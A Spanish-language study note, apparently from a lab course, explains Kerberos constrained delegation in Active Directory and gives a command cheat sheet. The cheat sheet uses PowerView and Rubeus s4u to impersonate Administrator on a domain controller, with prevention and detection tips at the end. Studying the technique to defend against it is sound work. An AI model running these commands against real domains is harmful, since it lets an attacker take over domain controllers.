---
tags:
  - activedirectory
  - delegation
  - kerberos
  - rubeus
---
## Conceptos Clave (TL;DR)

- **Kerberos Delegation**: una app accede a recursos de otro servidor en nombre del usuario. Tres tipos:
  - **Unconstrained** (la más amplia: delega a cualquier servicio).
  - **Constrained** (el usuario especifica a qué servicios puede delegar).
  - **Resource-based** (el equipo destino define en quién confía).
- Cualquier delegación es un riesgo. En **constrained**, con **S4U** se puede delegar incluso a otro servicio del mismo host (protocol transition: de LDAP a CIFS, HTTP, etc.).
- Una cuenta trusted for delegation comprometida puede pedir un ticket para cualquier usuario.

## Herramientas Clave

| Herramienta | Uso |
|---|---|
| PowerView | `Get-NetUser -TrustedToAuth` (enumera constrained delegation) |
| Rubeus | `hash`, `s4u` |

## Cheat Sheet de Comandos

```powershell
# 1. Enumerar cuentas con constrained delegation
Get-NetUser -TrustedToAuth   # ver msds-allowedtodelegateto (ej. HTTP/dc1)

# 2. Convertir la password a hash NTLM (rc4)
.\Rubeus.exe hash /password:Slavi123

# 3. S4U: pedir un ticket impersonando a Administrator para el servicio HTTP de DC1
.\Rubeus.exe s4u /user:webservice /rc4:<hash> /domain:eagle.local /impersonateuser:Administrator /msdsspn:"http/dc1" /dc:dc1.eagle.local /ptt
# /altservice permite pedir otros servicios: LDAP, CIFS, time, host

# 4. Usar el ticket
klist
Enter-PSSession dc1
```

## Prevención

- `Account is sensitive and cannot be delegated` en todos los usuarios privilegiados.
- Agregarlos al grupo **Protected Users**.
- Tratar toda cuenta con delegación como privilegiada: password fuerte (para que no caiga por Kerberoasting).

## Detección (logs)

- Correlacionar con PAWs (**4624**).
- Un logon con ticket delegado suele poblar el atributo **Transited Services** (resultado de un logon **S4U**).
